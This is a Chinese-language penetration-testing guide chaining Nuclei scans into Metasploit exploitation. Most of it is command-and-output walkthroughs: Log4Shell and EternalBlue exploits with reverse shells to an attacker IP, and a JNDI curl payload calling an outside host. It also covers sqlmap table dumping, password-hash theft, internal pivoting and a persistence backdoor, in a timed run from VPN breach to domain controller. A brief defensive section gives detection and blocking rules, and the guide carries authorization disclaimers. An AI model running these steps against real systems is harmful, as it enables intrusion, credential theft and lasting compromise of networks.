# Nuclei + Metasploit 完整攻擊鏈實戰指南

> **核心理念**：Nuclei（偵察兵）快速發現漏洞 → Metasploit（攻擊手）深入利用取得控制權

**[🏠 返回主筆記](../資安維運與漏洞總筆記.md)** | **[🔧 工具對比](./Nuclei-vs-Burp-Suite-工具對比指南.md)**

---

## 🎯 工具定位與角色分工

```
┌─────────────────────────────────────────────────┐
│                完整攻擊鏈                        │
├─────────────────────────────────────────────────┤
│                                                 │
│  第 1 階段：資產發現                             │
│  工具：Subfinder, Amass, Nmap                   │
│  目標：找出所有可攻擊的目標                      │
│                                                 │
│  ▼                                              │
│                                                 │
│  第 2 階段：漏洞掃描 ⭐ Nuclei                   │
│  工具：Nuclei                                   │
│  目標：快速確認哪些目標有漏洞                    │
│                                                 │
│  ▼                                              │
│                                                 │
│  第 3 階段：漏洞利用 ⭐ Metasploit               │
│  工具：Metasploit, sqlmap, 自訂 Exploit         │
│  目標：取得 Shell / 控制系統                     │
│                                                 │
│  ▼                                              │
│                                                 │
│  第 4 階段：後滲透                               │
│  工具：Meterpreter, Burp Suite                  │
│  目標：權限提升、橫向移動、持久化                │
│                                                 │
└─────────────────────────────────────────────────┘
```

---

## 📋 Nuclei vs Metasploit 核心差異

| 維度 | Nuclei | Metasploit |
|-----|--------|-----------|
| **角色定位** | 偵察兵（Scanner） | 攻擊手（Exploiter） |
| **核心功能** | 快速驗證漏洞是否存在 | 利用漏洞取得控制權 |
| **輸出結果** | 是/否有漏洞 | Shell / Meterpreter Session |
| **執行速度** | 極快（秒級） | 較慢（需要建立連線） |
| **適用場景** | 大規模掃描、CI/CD | 深度滲透、紅隊行動 |
| **破壞性** | 無（只檢測） | 高（可執行任意指令） |
| **學習曲線** | 低 | 中等 |

---

## 🔄 完整使用順序（5 步驟）

### 步驟 1：資產發現（找出所有目標）

```bash
# 子網域列舉
subfinder -d target.com -o subdomains.txt

# 存活主機探測
nmap -iL subdomains.txt -p 80,443,8080,8443 --open -oG - | \
  awk '/open/{print $2}' > alive-hosts.txt

# 結果範例
cat alive-hosts.txt
# https://app.target.com
# https://admin.target.com
# https://api.target.com
# ...共 150 個目標
```

---

### 步驟 2：Nuclei 快速漏洞掃描（5-10 分鐘）

```bash
# 掃描所有目標的 CRITICAL 漏洞
nuclei -l alive-hosts.txt \
  -t cves/ \
  -severity critical,high \
  -json-export nuclei-results.json \
  -o nuclei-results.txt

# 執行畫面
[INF] Using Nuclei Engine 2.9.15
[INF] Loading templates...
[INF] Templates loaded: 5847
[INF] Targets loaded: 150

[CRITICAL] CVE-2021-44228 [https://app.target.com]
[CRITICAL] CVE-2017-0144 [https://192.168.1.50:445]
[HIGH] CVE-2022-22965 [https://api.target.com:8080]
[HIGH] SQL Injection [https://admin.target.com/search]

[INF] Scan completed in 8m45s
```

---

### 步驟 3：篩選高價值目標

```bash
# 提取 CRITICAL 級別漏洞
cat nuclei-results.json | jq -r 'select(.info.severity=="critical") | .host' > critical-targets.txt

# 查看結果
cat critical-targets.txt
# https://app.target.com (Log4Shell)
# https://192.168.1.50 (EternalBlue)
```

**決策點**：
- ✅ 有 RCE 漏洞（Log4Shell, EternalBlue, Spring4Shell）→ 使用 Metasploit
- ⚠️ 有 SQLi 漏洞 → 使用 sqlmap
- ⚠️ 有 XSS/CSRF → 使用 Burp Suite 手動驗證

---

### 步驟 4：Metasploit 深入利用（針對每個目標）

#### 範例 A：利用 Log4Shell (CVE-2021-44228)

**Nuclei 確認有漏洞**：
```bash
nuclei -u https://app.target.com -t cves/2021/CVE-2021-44228.yaml
# [CRITICAL] Apache Log4j2 RCE [https://app.target.com]
```

**Metasploit 深入利用**：
```bash
# 啟動 Metasploit
msfconsole -q

# 搜尋 Exploit
msf6 > search log4shell

# 選擇並配置
msf6 > use exploit/multi/misc/log4shell_header_injection
msf6 exploit(log4shell) > show options

# 必須設定的參數
msf6 exploit(log4shell) > set RHOSTS app.target.com
msf6 exploit(log4shell) > set RPORT 443
msf6 exploit(log4shell) > set SSL true
msf6 exploit(log4shell) > set LHOST 192.168.1.100    # 你的攻擊機 IP
msf6 exploit(log4shell) > set LPORT 4444

# 執行攻擊
msf6 exploit(log4shell) > exploit

[*] Started reverse TCP handler on 192.168.1.100:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Apache Log4j 2.14.1 detected
[*] Injecting JNDI payload...
[*] Command shell session 1 opened
→ ✅ 成功取得 Shell！

# 互動式命令
C:\> whoami
nt authority\system

C:\> hostname
APP-SERVER-01
```

---

#### 範例 B：利用 EternalBlue (CVE-2017-0144)

**Nuclei 確認漏洞**：
```bash
nuclei -u 192.168.1.50 -t cves/2017/CVE-2017-0144.yaml
# [CRITICAL] MS17-010 EternalBlue [192.168.1.50:445]
```

**Metasploit 利用**：
```bash
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(ms17_010) > set RHOSTS 192.168.1.50
msf6 exploit(ms17_010) > set LHOST 192.168.1.100
msf6 exploit(ms17_010) > exploit

[*] Started reverse TCP handler
[*] Connecting to target for exploitation.
[*] Target OS: Windows 7 Ultimate 7601 Service Pack 1
[*] Sending all but last fragment of exploit packet
[*] Meterpreter session 1 opened
→ ✅ 取得 Meterpreter Session

meterpreter > sysinfo
Computer        : WIN7-PC
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64
System Language : en_US
Meterpreter     : x64/windows

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM  ← 已是最高權限
```

---

### 步驟 5：後滲透行動

```bash
# 在 Meterpreter Session 中執行

# 1. 截圖
meterpreter > screenshot

# 2. 列出目標機器上的所有使用者
meterpreter > run post/windows/gather/enum_logged_on_users

# 3. 竊取密碼雜湊
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
user:1001:aad3b435b51404eeaad3b435b51404ee:e52cac67419a9a224a3b108f3fa6cb6d:::

# 4. 橫向移動（攻擊內網其他機器）
meterpreter > route add 10.10.10.0/24 1  # 透過此 Session 路由內網流量
meterpreter > background

# 掃描內網其他主機
msf6 > use auxiliary/scanner/smb/smb_version
msf6 > set RHOSTS 10.10.10.0/24
msf6 > run

# 5. 建立持久化後門
meterpreter > run persistence -X -i 60 -p 5555 -r 192.168.1.100
```

---

## 🎯 不同漏洞類型的完整流程

### 類型 1：RCE 漏洞（Log4Shell、Spring4Shell、Struts2）

```bash
# Step 1: Nuclei 掃描
nuclei -u https://target.com -t cves/2021/ -severity critical

# Step 2: Metasploit 利用
msfconsole
msf6 > use exploit/multi/misc/log4shell_header_injection
msf6 > set RHOSTS target.com
msf6 > exploit
→ 取得 Shell

# Step 3: 後滲透
meterpreter > shell
$ id
$ cat /etc/passwd
```

---

### 類型 2：SQL Injection

```bash
# Step 1: Nuclei 掃描
nuclei -u https://target.com -t vulnerabilities/sqli/
# [HIGH] SQL Injection [https://target.com/api/search?q=test]

# Step 2: sqlmap 利用（不用 Metasploit）
sqlmap -u "https://target.com/api/search?q=test" \
  --batch \
  --dbs

# Step 3: 傾倒資料
sqlmap -u "https://target.com/api/search?q=test" \
  -D company_db \
  -T users \
  --dump
```

---

### 類型 3：未授權存取（配置錯誤）

```bash
# Step 1: Nuclei 掃描
nuclei -u https://target.com -t exposures/
# [MEDIUM] Exposed .git directory [https://target.com/.git/]

# Step 2: 手動利用（不用 Metasploit）
git-dumper https://target.com/.git/ ./dump
cd dump && git log
→ 可能發現原始碼、密碼、API Key
```

---

## 📊 漏洞類型決策樹

```
Nuclei 發現漏洞
        │
        ├─ RCE / 已知 CVE？
        │  └─ 使用 Metasploit
        │
        ├─ SQL Injection？
        │  └─ 使用 sqlmap
        │
        ├─ XSS / CSRF？
        │  └─ 使用 Burp Suite
        │
        ├─ 敏感資訊洩漏？
        │  └─ 手動確認（curl, wget）
        │
        └─ 配置錯誤？
           └─ 手動利用
```

---

## 🎯 實戰案例：從掃描到控制（完整時間軸）

### 背景

紅隊演練，目標是獲取某公司內網的控制權。

### 完整流程

```bash
# === 09:00 資產發現（15 分鐘）===
subfinder -d target-company.com -o subs.txt
# 發現 237 個子網域

httpx -l subs.txt -o alive.txt
# 確認 89 個存活

# === 09:15 Nuclei 掃描（20 分鐘）===
nuclei -l alive.txt -t cves/ -severity critical -o results.txt

# 發現 3 個 CRITICAL：
# 1. https://admin.target-company.com - Log4Shell
# 2. https://vpn.target-company.com - Fortinet CVE-2018-13379
# 3. 192.168.1.50:445 - EternalBlue (內網已探測到)

# === 09:35 選擇突破口 ===
# 決定：優先攻擊 VPN（可進入內網）

# === 09:40 Metasploit 利用 Fortinet VPN（10 分鐘）===
msfconsole
msf6 > use exploit/linux/http/fortinet_ssl_vpn_rce
msf6 > set RHOSTS vpn.target-company.com
msf6 > set LHOST 203.0.113.100
msf6 > exploit

[*] Meterpreter session 1 opened
→ ✅ 成功進入 DMZ

# === 09:50 內網探測（5 分鐘）===
meterpreter > run post/multi/recon/local_exploit_suggester
meterpreter > route add 10.10.10.0/24 1
meterpreter > background

msf6 > use auxiliary/scanner/portscan/tcp
msf6 > set RHOSTS 10.10.10.0/24
msf6 > run
# 發現 10.10.10.50 開放 445 (SMB)

# === 09:55 Nuclei 掃描內網（5 分鐘）===
# 透過 Pivot 掃描內網
nuclei -u 10.10.10.50 -t cves/2017/CVE-2017-0144.yaml -proxy socks5://127.0.0.1:1080
# [CRITICAL] EternalBlue detected

# === 10:00 攻擊內網 DC（5 分鐘）===
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 > set RHOSTS 10.10.10.50
msf6 > set SESSION 1  # 透過前一個 Session
msf6 > exploit

[*] Meterpreter session 2 opened
→ ✅ 取得 Domain Controller 控制權

# === 10:05 達成目標 ===
meterpreter > shell
C:\> whoami
NT AUTHORITY\SYSTEM

C:\> hostname
DC01-PROD
→ 🎯 演練成功，取得核心伺服器控制權
```

**總耗時**：65 分鐘（從零到 DC）

---

## ⚠️ Metasploit 常見錯誤與排除

### 錯誤 1：Exploit completed, but no session was created

**原因**：
- 防火牆阻擋反向連線
- LHOST 設定錯誤

**解決**：
```bash
# 檢查 LHOST 是否是目標可以連回來的 IP
msf6 > show options
# LHOST 應該是你的公網 IP 或目標可達的 IP

# 改用 Bind Shell（由攻擊者主動連進去）
msf6 > set PAYLOAD windows/meterpreter/bind_tcp
```

---

### 錯誤 2：Target is not vulnerable

**原因**：
- 目標已修補
- Nuclei 誤報

**解決**：
```bash
# 手動驗證
curl https://target.com -H "User-Agent: \${jndi:ldap://burpcollaborator.net/a}"

# 或用 Burp Suite 深入測試
```

---

### 錯誤 3：Connection timed out

**原因**：
- WAF/IPS 攔截
- 網路不通

**解決**：
```bash
# 檢查網路連通性
ping target.com
nc -zv target.com 443

# 改用其他 Payload
msf6 > show payloads
msf6 > set PAYLOAD linux/x64/meterpreter/reverse_https  # 改用 HTTPS
```

---

## 🛡️ 藍隊視角：如何偵測這個攻擊鏈

### SIEM 偵測規則

```yaml
# Splunk 偵測 Nuclei 掃描
source="firewall.log" 
| regex User-Agent="Nuclei"
| stats count by src_ip
| where count > 50

# 偵測 Metasploit Payload
source="ids.log"
| regex payload="meterpreter|msfvenom"
| table _time, src_ip, dest_ip, alert_msg
```

### 防禦措施

1. **WAF 攔截已知攻擊工具**
   ```nginx
   # ModSecurity 規則
   SecRule REQUEST_HEADERS:User-Agent "@rx Nuclei|Metasploit|sqlmap" \
     "id:1001,deny,status:403"
   ```

2. **網路隔離**
   - 阻止 DMZ 直接存取內網
   - 實施微分段（Micro-segmentation）

3. **持續漏洞掃描**
   - 在攻擊者之前用 Nuclei 掃自己的系統
   - CI/CD 整合 SCA 工具

---

## 📚 相關文件

- [Nuclei vs Burp Suite 工具對比](./Nuclei-vs-Burp-Suite-工具對比指南.md)
- [OWASP Top 10 - A03 供應鏈失效](../frameworks/OWASP/OWASP-Top-10-2025-深度剖析.md)
- [WAF 防禦能力分析](../defense/WAF防禦能力分析.md)
- [SIEM 規則模板庫](../defense/SIEM規則模板庫.md)

---

## 🎯 總結

### 使用順序口訣

```
1️⃣ Nuclei 快速掃（找出有漏洞的目標）
2️⃣ 篩選高價值（優先攻擊 CRITICAL）
3️⃣ Metasploit 深入利用（取得 Shell）
4️⃣ Meterpreter 後滲透（橫向移動）
5️⃣ 達成目標（控制核心系統）
```

### 關鍵原則

- ✅ **Nuclei 用於廣度** - 快速掃描大量目標
- ✅ **Metasploit 用於深度** - 深入利用取得控制權
- ✅ **兩工具互補** - 缺一不可
- ⚠️ **僅在授權環境使用** - 未授權使用屬違法

---

**建立日期**：2026-07-27  
**版本**：1.0  
**維護者**：CK Chiu

**⚠️ 合法使用聲明**：本指南僅供授權滲透測試、CTF 競賽、個人實驗室使用。未授權攻擊他人系統屬違法行為。
